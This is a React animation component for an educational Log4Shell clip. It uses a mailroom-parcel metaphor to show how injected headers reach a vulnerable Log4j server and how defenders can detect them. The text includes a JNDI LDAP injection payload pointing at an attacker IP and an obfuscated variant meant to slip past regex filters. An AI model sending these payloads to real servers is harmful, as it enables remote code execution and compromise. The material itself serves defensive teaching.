'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';

const FONT = 'ui-monospace, monospace';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'An inbound parcel rolls onto the mailroom sorting belt with a crafted return label',
    story: 'An ordinary-looking kraft parcel slides down the mailroom intake conveyor carrying an unusual bracketed pickup note stamped onto its return address.',
    technical: '198.51.100.42 sends GET /api/v2/health with X-Api-Version: ${jndi:ldap://198.51.100.42:1389/a}.',
  },
  {
    id: 1,
    tag: '02',
    title: 'The front-desk blue arch camera photographs every envelope label for DFIR logs',
    story: 'Before the parcel reaches the sorting floor, the glowing blue overhead arch camera snaps a crisp forensic photograph of the shipping label.',
    technical: 'Nginx EDGE-GW-02 logs full raw HTTP headers while Suricata SID 2034649 & OWASP CRS 944150 raise an ingress alert.',
  },
  {
    id: 2,
    tag: '03',
    title: 'Disguised nested wording slips past naive static regex WAF filters',
    story: 'A second parcel hides the exact same pickup note behind folded nested tabs, gliding right past a literal word-matching front-desk scanner.',
    technical: 'Obfuscated ${${lower:j}ndi:${lower:l}dap://...} evades literal "${jndi:" rules before Log4j expands it inside the JVM.',
  },
  {
    id: 3,
    tag: '04',
    title: 'EDGE-GW-02 forwards the logged header straight to the APP-JVM-01 printing press',
    story: 'Because disguised labels can slip past front-desk cameras, inner mailroom guards and press upgrades remain essential.',
    technical: 'Pair Nginx + Suricata SID 2034649 ingress logs with obfuscation-proof Zeek TCP/1389 egress and auditd execve rules.',
  },
];

const CAMERAS = [
  { id: 'WIDE', transform: 'scale(1)' },
  { id: 'BELT IN', transform: 'scale(1.24) translate(105px, -16px)' },
  { id: 'ARCH CAM', transform: 'scale(1.28) translate(-6px, -22px)' },
  { id: 'PRESS IN', transform: 'scale(1.24) translate(-96px, -16px)' },
];

export function Log4jStep1IngressClip() {
  const build = useCallback(({ root, setBeat }: ClipTimelineApi) => {
    const q = (sel: string) => root.querySelectorAll(sel);
    const tl = gsap.timeline();

    tl.set(q('.l4s1-parcel-std'), { x: -120, opacity: 0.25 });
    tl.set(q('.l4s1-parcel-obf'), { x: -160, opacity: 0 });
    tl.set(q('.l4s1-scan-cone'), { opacity: 0.14 });
    tl.set(q('.l4s1-flash'), { opacity: 0 });
    tl.set(q('.l4s1-cam-card'), { y: 12, opacity: 0.2 });
    tl.set(q('.l4s1-bypass-badge'), { scale: 0.85, opacity: 0, transformOrigin: 'center center' });
    tl.set(q('.l4s1-press-in'), { opacity: 0.3 });
    tl.set(q('.l4s1-bar'), { y: 14, opacity: 0.22 });

    // Beat 0: Standard parcel rolls down the ribbed sorting belt toward the blue arch camera
    tl.addLabel('b0').call(() => setBeat(0), [], 'b0');
    tl.to(q('.l4s1-roller'), { rotation: 220, duration: clipPace.travel + 0.6, ease: 'none', transformOrigin: 'center center' }, 'b0');
    tl.to(q('.l4s1-parcel-std'), { x: 118, opacity: 1, duration: clipPace.travel, ease: 'power2.out' }, 'b0');
    tl.to({}, { duration: clipPace.hold });

    // Beat 1: Blue arch camera flashes & logs raw header into EDGE-GW-02 / Suricata 2034649
    tl.addLabel('b1').call(() => setBeat(1), [], 'b1');
    tl.to(q('.l4s1-scan-cone'), { opacity: 0.72, duration: 0.35, ease: 'power2.out' }, 'b1');
    tl.to(q('.l4s1-flash'), { opacity: 0.9, duration: 0.14, yoyo: true, repeat: 1 }, 'b1+=0.12');
    tl.to(q('.l4s1-cam-card'), { y: 0, opacity: 1, duration: clipPace.teach, ease: 'power2.out' }, 'b1+=0.15');
    tl.to(q('.l4s1-parcel-std'), { x: 250, duration: 0.9, ease: 'power1.inOut' }, 'b1+=0.25');
    tl.to({}, { duration: clipPace.hold });

    // Beat 2: Disguised obfuscated parcel slips under static regex filter
    tl.addLabel('b2').call(() => setBeat(2), [], 'b2');
    tl.to(q('.l4s1-roller'), { rotation: 460, duration: clipPace.travel + 0.5, ease: 'none', transformOrigin: 'center center' }, 'b2');
    tl.to(q('.l4s1-parcel-std'), { x: 430, opacity: 0.45, duration: 0.9, ease: 'power2.in' }, 'b2');
    tl.to(q('.l4s1-parcel-obf'), { x: 112, opacity: 1, duration: clipPace.travel, ease: 'power2.out' }, 'b2+=0.12');
    tl.to(q('.l4s1-bypass-badge'), { scale: 1, opacity: 1, duration: clipPace.teach, ease: 'back.out(1.6)' }, 'b2+=0.45');
    tl.to({}, { duration: clipPace.hold });

    // Beat 3: Parcel enters APP-JVM-01 copper mailroom press intake & bottom DFIR rule activates
    tl.addLabel('b3').call(() => setBeat(3), [], 'b3');
    tl.to(q('.l4s1-parcel-obf'), { x: 356, duration: 1.0, ease: 'power2.inOut' }, 'b3');
    tl.to(q('.l4s1-press-in'), { opacity: 1, duration: 0.5, ease: 'power2.out' }, 'b3+=0.15');
    tl.to(q('.l4s1-bar'), { y: 0, opacity: 1, duration: clipPace.teach, ease: 'power2.out' }, 'b3+=0.2');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage
      testId="technical-clip-log4j-step1"
      stageLabel="STEP #1"
      mitreId="T1190"
      beats={BEATS}
      cameras={CAMERAS}
      build={build}
    >
      <svg
        viewBox="0 0 1200 640"
        className="block h-full w-full"
        role="img"
        aria-label="Automated corporate mailroom sorting belt carrying standard and obfuscated JNDI parcels under the EDGE-GW-02 blue front-desk arch camera toward the APP-JVM-01 copper press"
      >
        <defs>
          <linearGradient id="l4s1-wall" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#1e1b24" />
            <stop offset="65%" stopColor="#141824" />
            <stop offset="100%" stopColor="#0c111d" />
          </linearGradient>
          <linearGradient id="l4s1-kraft" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#e7b980" />
            <stop offset="55%" stopColor="#c78e52" />
            <stop offset="100%" stopColor="#946232" />
          </linearGradient>
          <linearGradient id="l4s1-kraft-dark" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#d99a62" />
            <stop offset="100%" stopColor="#7c4724" />
          </linearGradient>
          <linearGradient id="l4s1-steel" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#475569" />
            <stop offset="50%" stopColor="#1e293b" />
            <stop offset="100%" stopColor="#0f172a" />
          </linearGradient>
          <linearGradient id="l4s1-copper" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#e59a66" />
            <stop offset="50%" stopColor="#b85c2d" />
            <stop offset="100%" stopColor="#6c2d13" />
          </linearGradient>
          <linearGradient id="l4s1-scan" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#38bdf8" stopOpacity="0.68" />
            <stop offset="100%" stopColor="#38bdf8" stopOpacity="0.02" />
          </linearGradient>
          <linearGradient id="l4s1-belt" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#334155" />
            <stop offset="100%" stopColor="#0f172a" />
          </linearGradient>
          <pattern id="l4s1-brick" width="48" height="22" patternUnits="userSpaceOnUse">
            <rect width="48" height="22" fill="none" />
            <rect x="1" y="1" width="22" height="9" rx="1" fill="#3a2323" fillOpacity="0.32" />
            <rect x="25" y="1" width="22" height="9" rx="1" fill="#462826" fillOpacity="0.28" />
            <rect x="13" y="12" width="22" height="9" rx="1" fill="#3c2220" fillOpacity="0.3" />
            <rect x="-11" y="12" width="22" height="9" rx="1" fill="#321d1d" fillOpacity="0.26" />
            <rect x="37" y="12" width="22" height="9" rx="1" fill="#321d1d" fillOpacity="0.26" />
          </pattern>
        </defs>

        <FilmBackdrop prefix="l4s1" />

        {/* Architectural Mailroom Cross-Section Background */}
        <rect x="26" y="48" width="1148" height="432" rx="14" fill="url(#l4s1-wall)" stroke="#334155" strokeWidth="1.6" />
        <rect x="28" y="50" width="1144" height="316" rx="12" fill="url(#l4s1-brick)" />
        {/* Warm Mailroom Terrazzo Floor Strip */}
        <rect x="28" y="366" width="1144" height="112" fill="#182132" />
        <line x1="28" y1="366" x2="1172" y2="366" stroke="#b48a54" strokeWidth="2.4" strokeOpacity="0.55" />
        {/* Mailroom Industrial Window Left */}
        <rect x="52" y="76" width="150" height="106" rx="4" fill="#0d1b2e" stroke="#64748b" strokeWidth="2.2" />
        <line x1="127" y1="76" x2="127" y2="182" stroke="#475569" strokeWidth="2" />
        <line x1="52" y1="129" x2="202" y2="129" stroke="#475569" strokeWidth="2" />
        <text x="127" y="108" textAnchor="middle" fill="#7dd3fc" fontSize="9.5" fontFamily={FONT} opacity="0.8">
          EXTERNAL INTAKE
        </text>
        <text x="127" y="156" textAnchor="middle" fill="#fde68a" fontSize="10" fontWeight="700" fontFamily={FONT}>
          198.51.100.42
        </text>

        {/* Top Scene Header */}
        <text x="28" y="30" fill="#e2e8f0" fontSize="12" fontWeight="700" fontFamily={FONT} letterSpacing="0.1em">
          LOG4SHELL · STEP #1 · AUTOMATED MAILROOM SORTING BELT &amp; FRONT-DESK ARCH CAMERA
        </text>
        <text x="1172" y="30" textAnchor="end" fill="#7dd3fc" fontSize="11.5" fontFamily={FONT}>
          EDGE-GW-02 (NGINX + SURICATA 2034649) → APP-JVM-01:8080
        </text>

        {/* Exterior Mail Drop Chute (Left Wall) */}
        <path d="M28 242 L134 242 L152 332 L28 332 Z" fill="url(#l4s1-steel)" stroke="#94a3b8" strokeWidth="2" />
        <rect x="40" y="256" width="84" height="62" rx="4" fill="#09111f" stroke="#f59e0b" strokeWidth="1.6" />
        <text x="82" y="280" textAnchor="middle" fill="#fde68a" fontSize="9.5" fontWeight="700" fontFamily={FONT}>
          HTTPS :443
        </text>
        <text x="82" y="298" textAnchor="middle" fill="#cbd5e1" fontSize="8.8" fontFamily={FONT}>
          GET /api/v2
        </text>

        {/* Sorting Belt Conveyor Frame & Legs */}
        <rect x="130" y="328" width="760" height="30" rx="14" fill="url(#l4s1-belt)" stroke="#94a3b8" strokeWidth="2.2" />
        <line x1="148" y1="336" x2="872" y2="336" stroke="#64748b" strokeWidth="2" strokeDasharray="16 10" />
        {/* Steel Support Legs */}
        <rect x="180" y="358" width="16" height="84" fill="#334155" stroke="#64748b" strokeWidth="1.4" />
        <rect x="480" y="358" width="16" height="84" fill="#334155" stroke="#64748b" strokeWidth="1.4" />
        <rect x="784" y="358" width="16" height="84" fill="#334155" stroke="#64748b" strokeWidth="1.4" />
        <rect x="164" y="438" width="48" height="8" rx="3" fill="#475569" />
        <rect x="464" y="438" width="48" height="8" rx="3" fill="#475569" />
        <rect x="768" y="438" width="48" height="8" rx="3" fill="#475569" />

        {/* Conveyor Rollers */}
        {[168, 252, 336, 420, 504, 588, 672, 756, 840].map((cx) => (
          <g key={cx} transform={`translate(${cx}, 343)`}>
            <g className="l4s1-roller">
              <circle cx="0" cy="0" r="10" fill="#1e293b" stroke="#cbd5e1" strokeWidth="1.8" />
              <line x1="-7" y1="0" x2="7" y2="0" stroke="#f59e0b" strokeWidth="1.6" />
              <line x1="0" y1="-7" x2="0" y2="7" stroke="#f59e0b" strokeWidth="1.6" />
              <circle cx="0" cy="0" r="2.5" fill="#fde68a" />
            </g>
          </g>
        ))}

        {/* Blue Arch Camera Gantry (EDGE-GW-02) */}
        <g transform="translate(404, 128)">
          {/* Twin Arch Pillars */}
          <rect x="0" y="34" width="22" height="284" rx="4" fill="url(#l4s1-steel)" stroke="#38bdf8" strokeWidth="1.8" />
          <rect x="218" y="34" width="22" height="284" rx="4" fill="url(#l4s1-steel)" stroke="#38bdf8" strokeWidth="1.8" />
          {/* Overhead Arch Bridge */}
          <rect x="-10" y="0" width="260" height="46" rx="10" fill="#0c2640" stroke="#38bdf8" strokeWidth="2.4" />
          <text x="120" y="20" textAnchor="middle" fill="#e0f2fe" fontSize="11" fontWeight="700" fontFamily={FONT}>
            EDGE-GW-02 · FRONT-DESK ARCH CAMERA
          </text>
          <text x="120" y="36" textAnchor="middle" fill="#7dd3fc" fontSize="9.5" fontFamily={FONT}>
            Nginx Access Logs + Suricata SID 2034649
          </text>
          {/* Optical Camera Lens Housing */}
          <rect x="88" y="46" width="64" height="22" rx="5" fill="#1e293b" stroke="#7dd3fc" strokeWidth="1.6" />
          <circle cx="120" cy="57" r="7" fill="#0284c7" stroke="#bae6fd" strokeWidth="1.8" />
          {/* Volumetric Blue Scan Cone */}
          <g className="l4s1-scan-cone">
            <polygon points="104,68 136,68 214,200 26,200" fill="url(#l4s1-scan)" />
            <line x1="34" y1="196" x2="206" y2="196" stroke="#38bdf8" strokeWidth="2" strokeDasharray="6 4" />
          </g>
          {/* Shutter Flash */}
          <g className="l4s1-flash">
            <circle cx="120" cy="64" r="34" fill="#bae6fd" fillOpacity="0.45" />
          </g>
        </g>

        {/* Parcel #1: Standard JNDI Return Label */}
        <g transform="translate(274, 244)">
          <g className="l4s1-parcel-std">
            {/* Kraft Cardboard Box + 3D Top Bevel */}
            <polygon points="0,12 18,0 218,0 200,12" fill="#e9c18a" stroke="#78350f" strokeWidth="1.6" />
            <rect x="0" y="12" width="200" height="72" rx="4" fill="url(#l4s1-kraft)" stroke="#78350f" strokeWidth="2" />
            <polygon points="200,12 218,0 218,60 200,84" fill="#8b5a2b" stroke="#78350f" strokeWidth="1.6" />
            {/* Packing Tape Strip */}
            <rect x="86" y="12" width="28" height="72" fill="#fde68a" fillOpacity="0.28" />
            {/* White Stamped Shipping Label */}
            <rect x="10" y="20" width="180" height="54" rx="3" fill="#fffbeb" stroke="#dc2626" strokeWidth="1.8" />
            <text x="18" y="34" fill="#991b1b" fontSize="8.8" fontWeight="700" fontFamily={FONT}>
              X-Api-Version: (RAW HEADER)
            </text>
            <text x="18" y="50" fill="#b91c1c" fontSize="8.6" fontWeight="700" fontFamily={FONT}>
              {'${jndi:ldap://198.51.100.42'}
            </text>
            <text x="18" y="64" fill="#92400e" fontSize="8.6" fontWeight="700" fontFamily={FONT}>
              {':1389/a}'}
            </text>
          </g>
        </g>

        {/* Parcel #2: Obfuscated Nested Return Label */}
        <g transform="translate(274, 244)">
          <g className="l4s1-parcel-obf">
            <polygon points="0,12 18,0 226,0 208,12" fill="#d99a62" stroke="#7f1d1d" strokeWidth="1.6" />
            <rect x="0" y="12" width="208" height="72" rx="4" fill="url(#l4s1-kraft-dark)" stroke="#f43f5e" strokeWidth="2.2" />
            <polygon points="208,12 226,0 226,60 208,84" fill="#6b2b1d" stroke="#7f1d1d" strokeWidth="1.6" />
            <rect x="10" y="20" width="188" height="54" rx="3" fill="#fff1f2" stroke="#e11d48" strokeWidth="1.8" />
            <text x="18" y="34" fill="#be123c" fontSize="8.6" fontWeight="700" fontFamily={FONT}>
              DISGUISED NESTED RETURN LABEL
            </text>
            <text x="18" y="50" fill="#881337" fontSize="8.5" fontWeight="700" fontFamily={FONT}>
              {'${${lower:j}ndi:${lower:l}dap:'}
            </text>
            <text x="18" y="64" fill="#be123c" fontSize="8.4" fontWeight="700" fontFamily={FONT}>
              {'//198.51.100.42:1389/a}'}
            </text>
          </g>
        </g>

        {/* Front-Desk Camera Evidence Card */}
        <g transform="translate(242, 64)">
          <g className="l4s1-cam-card">
            <rect x="0" y="0" width="278" height="54" rx="8" fill="#082f49" stroke="#38bdf8" strokeWidth="1.8" />
            <text x="14" y="21" fill="#7dd3fc" fontSize="10" fontWeight="700" fontFamily={FONT}>
              SNAPSHOT CAPTURED · SURICATA 2034649
            </text>
            <text x="14" y="40" fill="#e0f2fe" fontSize="9.4" fontFamily={FONT}>
              OWASP CRS 944150 · Logged raw HTTP header
            </text>
          </g>
        </g>

        {/* Static WAF Bypass Warning Badge */}
        <g transform="translate(552, 64)">
          <g className="l4s1-bypass-badge">
            <rect x="0" y="0" width="310" height="54" rx="8" fill="#4c0519" stroke="#fb7185" strokeWidth="2" />
            <text x="14" y="21" fill="#fecdd3" fontSize="10" fontWeight="700" fontFamily={FONT}>
              NAIVE REGEX MISS · NESTED SUBSTITUTION
            </text>
            <text x="14" y="40" fill="#fde68a" fontSize="9.4" fontFamily={FONT}>
              WAF alone is not enough → inner guards vital
            </text>
          </g>
        </g>

        {/* Right Side: Copper Printing Press Intake Mouth (APP-JVM-01) */}
        <g transform="translate(888, 134)">
          <g className="l4s1-press-in">
            {/* Copper Press Body */}
            <rect x="0" y="0" width="256" height="314" rx="14" fill="url(#l4s1-copper)" stroke="#fdba74" strokeWidth="2.4" />
            <rect x="16" y="16" width="224" height="44" rx="6" fill="#2c1208" stroke="#f59e0b" strokeWidth="1.6" />
            <text x="128" y="34" textAnchor="middle" fill="#fde68a" fontSize="11" fontWeight="700" fontFamily={FONT}>
              APP-JVM-01 · COPPER PRESS
            </text>
            <text x="128" y="51" textAnchor="middle" fill="#fda4af" fontSize="9.5" fontFamily={FONT}>
              log4j-core-2.14.1 · PID 4418
            </text>
            {/* Press Intake Slot */}
            <rect x="-8" y="158" width="28" height="72" rx="4" fill="#0f172a" stroke="#f59e0b" strokeWidth="2" />
            {/* Cutaway Preview Window */}
            <rect x="28" y="76" width="200" height="128" rx="8" fill="#0f172a" stroke="#f59e0b" strokeWidth="1.8" />
            <text x="128" y="102" textAnchor="middle" fill="#7dd3fc" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
              logger.info(xApiVersion)
            </text>
            <text x="128" y="128" textAnchor="middle" fill="#fde68a" fontSize="9.6" fontFamily={FONT}>
              formatMsgNoLookups = false
            </text>
            <text x="128" y="154" textAnchor="middle" fill="#fda4af" fontSize="9.8" fontWeight="700" fontFamily={FONT}>
              Hands label straight to
            </text>
            <text x="128" y="174" textAnchor="middle" fill="#fda4af" fontSize="9.8" fontWeight="700" fontFamily={FONT}>
              MessagePatternConverter
            </text>
            {/* Brass Rivets */}
            <circle cx="24" cy="296" r="5" fill="#fde68a" />
            <circle cx="232" cy="296" r="5" fill="#fde68a" />
            <text x="128" y="292" textAnchor="middle" fill="#fffbeb" fontSize="9.5" fontWeight="700" fontFamily={FONT}>
              BILLING-API.JAR :8080
            </text>
          </g>
        </g>

        {/* Bottom DFIR Telemetry Bar */}
        <g transform="translate(56, 504)">
          <g className="l4s1-bar">
            <rect x="0" y="0" width="1088" height="96" rx="12" fill="#0f172a" stroke="#38bdf8" strokeWidth="2.2" />
            <rect x="18" y="18" width="186" height="60" rx="8" fill="#0c4a6e" stroke="#7dd3fc" strokeWidth="1.6" />
            <text x="111" y="44" textAnchor="middle" fill="#e0f2fe" fontSize="12" fontWeight="700" fontFamily={FONT}>
              INGRESS TRIPWIRE
            </text>
            <text x="111" y="64" textAnchor="middle" fill="#fde68a" fontSize="10" fontFamily={FONT}>
              MITRE T1190
            </text>
            <text x="224" y="42" fill="#f8fafc" fontSize="13" fontWeight="700" fontFamily={FONT}>
              DFIR RULE: Capture full Nginx headers &amp; Suricata SID 2034649 / OWASP CRS 944150 at EDGE-GW-02
            </text>
            <text x="224" y="68" fill="#fde68a" fontSize="11.2" fontFamily={FONT}>
              Never trust edge regex alone: pair ingress camera logs with Log4j 2.17.1+ patching, Zeek egress &amp; auditd
            </text>
          </g>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
